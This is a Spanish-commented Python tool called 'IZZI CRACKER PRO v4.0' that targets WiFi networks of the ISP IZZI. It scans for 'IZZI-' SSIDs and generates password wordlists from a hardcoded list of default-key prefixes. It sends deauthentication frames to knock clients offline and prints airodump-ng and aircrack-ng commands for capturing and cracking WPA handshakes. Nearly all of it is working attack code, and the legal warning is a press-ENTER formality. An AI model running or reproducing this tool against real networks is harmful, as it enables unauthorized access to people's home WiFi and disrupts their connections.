#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
IZZI CRACKER PRO v4.0
Herramienta profesional para auditoría de redes IZZI
"""
import os
import re
import time
import random
from progress.bar import Bar
from wifi import Cell
import netifaces
from scapy.all import Dot11, RadioTap, Dot11Deauth, sendp
from colorama import Fore, Style

# ================= CONFIGURACIÓN =================
IZZI_PREFIX = "IZZI-"
WORDLIST_DIR = "izzicrack_wordlists"
LOG_FILE = "izzicrack_audit.log"
DEAUTH_PACKETS = 15  # Paquetes de deautenticación a enviar

# ========== DATABASE DE CONTRASEÑAS IZZI ==========
IZZI_PASS_DB = [
    'DCA633', 'A405D6', 'F863D9', 'A4438C', 'A0E7AE', 'D46C6D', '2C00AB', '70DFF7',
    '1C937C', 'F8790A', 'E4F75B', 'B05DD4', 'A8705D', 'A0687E', '84BB69', '20F375',
    'ACEC80', 'C005C2', '001DCE', 'E0B70A', 'C83FB4', '901ACA', '14ABF0', '306023',
    '903EAB', '001DD6', '001C12', '74E7C6', '00230B', '0026BA', '001AAD', '001404',
    '0025F1', '0025F2', '0024C1', '3C438E', '94CCB9', '0011AE', '001F7E', '001ADB',
    '0023A3', '002375', '00128A', '00D088', '000B06', '001180', '00159A', '0015A8',
    '0016B5', '001700', 'A47AA4', 'CC7D37', '74EAE8', '986B3D', '341FE4', '5CB066',
    '707630', '84E058', '00D037', '0026D9', '8496D8', 'A0C562', 'D0E54D', '446AB7',
    '00ACE0', '2CA17D', '98F7D7', 'F40E83', '20F19E', '5819F8', 'EC7097', '2C9569',
    'B4F2E8', 'F0FCC8', 'A8F5DD', '948FCF', '1820D5', '88EF16', 'ACDB48', 'C863FC',
    '946269', '8C5A25', 'ACF8CC', '404C77', 'A897CD', '1005B1', '3C7A8A', '5465DE',
    'F8EDA5', '207355', '1C1B68', '3C36E4', '083E0C', '407009', '94877C', 'E8892C',
    '5C571A', '8C7F3B', 'E83381', 'D40598', '78719C', '6CCA08', '601971', '0003E0',
    '000CE5', '001675', '0017E2', '40B7F3', '90B134', '20E564', '001596', '0015D0',
    '002641', '002493', '001E8D', '001B52', '0023ED', '0023A2', '0012C9', '001DBE',
    '001D6B', '001BDD', '002180', '00211E', 'A4ED4E', '64ED57', '001A77', '001A66',
    '001A1B', '00195E', '00192C', 'B077AC', 'B81619', 'C0C522', 'F8A097', '000E5C',
    '70B14E', '400D10', '5CE30E', '48D343', '1835D1', 'B0DAF9', '608CE6', 'BC2E48',
    '6402CB', '189C27', 'F82DC0', '704FB8', 'D4AB82', '6CA604', '5075F1', '109397',
    '80E540', 'ECA940', 'D404CD', '203D66', 'D40AA9', 'CC65AD', '789684', 'E8ED05',
    '8C09F4', '001DD2', '001DCD', '900DCB', 'E83EFC', '7CBFB1', '001311', '0019A6',
    '001626', '002136', '0050E3', '745612', '001ADE', '0023EE', '001371', '001E5A',
    '001CC1', '002636', '2C9E5F', '40FC89', 'E46449', 'A41588', '38700C', '044E5A',
    'FC51A4', 'BC644B', '287AEE', '44AAF5', '80F503', 'A055DE', 'D42C0F', 'FC6FB7',
    'FC8E7E', '003676', '7823AE', '105611', '18B81F', '984B4A', 'E8825B', '509551',
    'F88B37', '240A63', '88964E', 'CC75E2', '748A0D', '14D4FE', 'E49F1E', '402B50',
    '705425', '8C61A3', 'FCAE34', 'F0AF85', '8871B1', 'C85261', '60D248', 'A49813',
    '98F781', '10868C', '384C90', '000FCC', 'D039B3', 'BCCAB5', '90C792', '5C8FE0',
    'ACB313', '001DD3', '001DD0', '0015D1', '8461A0', '3CDFA9', '0CF893', '0000CA',
    '0015A4', '0015A3', '0015A2', '0015CE', 'F87B7A', '0023AF', '002395', '001CFB',
    '001FC4', '00152F', '707E43', '8096B1', '00E06F', '0019C0', '0014E8', '00149A',
    '0022B4', '002210', '0024A1', '002642', '0004BD', '000F9F', '00111A', '0017EE',
    'C8AA21', 'DC4517', 'F80BBE', '5856E8', '641269', '28C87A', 'D82522', 'E0B7B1',
    '005094', '2C9924', 'E02202', '2C7E81', '4C38D8', 'D4B27A', '8C5BF0', '0CEAC9',
    '3C0461', '4434A7', '2C584F', '4C1265', '9CC8FC', 'D43FCB', '6092F5', 'C089AB',
    '14C03E', '0CB771', '786A1F', '2494CB', 'C09435', '50A5DC', '5860D8', 'BC5BD5',
    '484EFC', '6C639C', '44E137', '14CFE2', '6455B1', '0000C5', 'CCA462', '001DD4',
    '001DD5', '001DCF', '001DD1', '9C3426', '0015CF', '002374', '0018C0', '0018A4',
    '001E46', '001C11', '001784', '1C1448', '6CC1D2', '145BD1', '001225', '00909C',
    '00080E', '0024A0', '002495', '74F612', '002143', 'E48399', '3C754A', 'E86D52',
    '386BBB', '002040', 'A811FC', '94E8C5', '7085C6', '001CC3', '347A60', '54E2E0',
    '7C2634', '2C1DB8', 'E45740', '909D7D', 'B0935B', 'A89FEC', 'C0A00D', 'B083D6',
    'F8F532'
]

# ================= FUNCIONES AVANZADAS =================
def mostrar_banner():
    """Muestra el banner de la herramienta"""
    print(Fore.GREEN + Style.BRIGHT + """
    ██╗███████╗███████╗██╗     ██╗  ██╗██╗
    ██║╚══███╔╝╚══███╔╝██║     ██║  ██║██║
    ██║  ███╔╝   ███╔╝ ██║     ███████║██║
    ██║ ███╔╝   ███╔╝  ██║     ██╔══██║██║
    ██║███████╗███████╗███████╗██║  ██║██║
    ╚═╝╚══════╝╚══════╝╚══════╝╚═╝  ╚═╝╚═╝
    """ + Style.RESET_ALL)
    print(Fore.CYAN + "    IZZI CRACKER PRO v4.0 - Herramienta de Auditoría WiFi")
    print(Fore.YELLOW + "    [!] Uso exclusivo para pruebas de seguridad autorizadas\n" + Style.RESET_ALL)

def crear_directorios():
    """Crea los directorios necesarios"""
    os.makedirs(WORDLIST_DIR, exist_ok=True)

def validar_mac(mac):
    """Valida una dirección MAC"""
    return re.match(r'^([0-9A-Fa-f]{2}[:-]){5}([0-9A-Fa-f]{2})$', mac)

def generar_wordlist(ssid, bssid):
    """Genera wordlist avanzada con múltiples patrones"""
    if not ssid.startswith(IZZI_PREFIX):
        print(Fore.RED + "\n[!] El SSID no es de una red IZZI" + Style.RESET_ALL)
        return None

    bssid_prefix = bssid[:8].replace(":", "")
    ssid_suffix = ssid.split("-")[1] if "-" in ssid else "XXXX"

    filename = f"{WORDLIST_DIR}/{ssid}_advanced.txt"
    
    try:
        with open(filename, "w") as f:
            bar = Bar(Fore.GREEN + "[+] Generando wordlist" + Style.RESET_ALL, max=len(IZZI_PASS_DB)*100)
            
            # Patrón 1: PrefijoBSSID + Num(00-99) + SufijoSSID (Ej: DCA63301ABCD)
            for pass_prefix in IZZI_PASS_DB:
                for num in range(100):
                    f.write(f"{pass_prefix}{num:02d}{ssid_suffix}\n")
                    bar.next()
            
            # Patrón 2: SufijoSSID + PrefijoBSSID + Num (Ej: ABCDDCA63301)
            for pass_prefix in IZZI_PASS_DB:
                for num in range(100):
                    f.write(f"{ssid_suffix}{pass_prefix}{num:02d}\n")
                    bar.next()
            
            bar.finish()
        
        print(Fore.GREEN + f"\n[+] Wordlist generada: {filename}" + Style.RESET_ALL)
        return filename
        
    except Exception as e:
        print(Fore.RED + f"\n[!] Error al generar wordlist: {e}" + Style.RESET_ALL)
        return None

def ataque_deauth(bssid, interface):
    """Ejecuta ataque de deautenticación"""
    if not validar_mac(bssid):
        print(Fore.RED + "\n[!] BSSID no válido" + Style.RESET_ALL)
        return False

    print(Fore.YELLOW + f"\n[!] Iniciando ataque DEAUTH a {bssid}..." + Style.RESET_ALL)
    
    try:
        # Configuración profesional del paquete
        pkt = RadioTap() / Dot11(
            addr1="ff:ff:ff:ff:ff:ff",  # Broadcast
            addr2=bssid,
            addr3=bssid
        ) / Dot11Deauth(reason=7)  # Código 7: Station leaving
        
        # Envío con randomización
        sendp(
            pkt,
            iface=interface,
            count=DEAUTH_PACKETS,
            inter=random.uniform(0.1, 0.5),
            verbose=0
        )
        
        print(Fore.GREEN + "[+] Ataque DEAUTH completado" + Style.RESET_ALL)
        return True
        
    except Exception as e:
        print(Fore.RED + f"[!] Error en ataque DEAUTH: {e}" + Style.RESET_ALL)
        return False

def escanear_redes(interface):
    """Escanea redes WiFi disponibles"""
    print(Fore.CYAN + f"\n[*] Escaneando redes en {interface}..." + Style.RESET_ALL)
    
    try:
        celdas = Cell.all(interface)
        redes_izzi = []
        
        for celda in celdas:
            if celda.ssid and celda.ssid.startswith(IZZI_PREFIX):
                redes_izzi.append({
                    "SSID": celda.ssid,
                    "BSSID": celda.address,
                    "Canal": celda.channel,
                    "Señal": celda.quality
                })
        
        if not redes_izzi:
            print(Fore.YELLOW + "\n[!] No se encontraron redes IZZI" + Style.RESET_ALL)
            return None
            
        print(Fore.GREEN + "\n[+] Redes IZZI encontradas:" + Style.RESET_ALL)
        for i, red in enumerate(redes_izzi):
            print(f"  [{i}] {red['SSID']} (BSSID: {red['BSSID']}, Canal: {red['Canal']})")
        
        return redes_izzi
        
    except Exception as e:
        print(Fore.RED + f"\n[!] Error al escanear: {e}" + Style.RESET_ALL)
        return None

def modo_automatico():
    """Modo automático integrado: Escaneo + Ataque"""
    interfaces = netifaces.interfaces()
    
    print(Fore.CYAN + "\n[*] Interfaces de red disponibles:" + Style.RESET_ALL)
    for i, iface in enumerate(interfaces):
        print(f"  [{i}] {iface}")
    
    try:
        iface_idx = int(input(Fore.GREEN + "\n[?] Selecciona interfaz: " + Style.RESET_ALL))
        iface = interfaces[iface_idx]
        
        redes = escanear_redes(iface)
        if not redes:
            return
            
        red_idx = int(input(Fore.GREEN + "\n[?] Selecciona red a atacar: " + Style.RESET_ALL))
        red = redes[red_idx]
        
        # Generar wordlist
        wordlist = generar_wordlist(red["SSID"], red["BSSID"])
        if not wordlist:
            return
            
        # Ataque DEAUTH
        if ataque_deauth(red["BSSID"], iface):
            print(Fore.CYAN + "\n[+] Instrucciones para capturar handshake:" + Style.RESET_ALL)
            print(f"  1. Ejecuta en otra terminal:")
            print(f"     {Fore.YELLOW}sudo airodump-ng -c {red['Canal']} --bssid {red['BSSID']} -w captura {iface}{Style.RESET_ALL}")
            print(f"  2. Espera a ver 'WPA handshake' junto a la dirección MAC")
            print(f"  3. Para crackear ejecuta:")
            print(f"     {Fore.YELLOW}aircrack-ng -w {wordlist} captura-01.cap{Style.RESET_ALL}")
            
    except (ValueError, IndexError):
        print(Fore.RED + "\n[!] Selección inválida" + Style.RESET_ALL)
    except Exception as e:
        print(Fore.RED + f"\n[!] Error: {e}" + Style.RESET_ALL)

# ================= EJECUCIÓN PRINCIPAL =================
if __name__ == "__main__":
    mostrar_banner()
    
    # Advertencia legal
    print(Fore.RED + Style.BRIGHT + "[!] ADVERTENCIA LEGAL:" + Style.RESET_ALL)
    print("Este software es solo para pruebas de seguridad autorizadas.")
    print("El uso en redes sin permiso explícito es ilegal.\n")
    
    input("Presiona ENTER para confirmar que tienes autorización...")
    
    crear_directorios()
    modo_automatico()
    
    print(Fore.CYAN + "\n[+] Proceso completado. Revise los archivos generados." + Style.RESET_ALL)
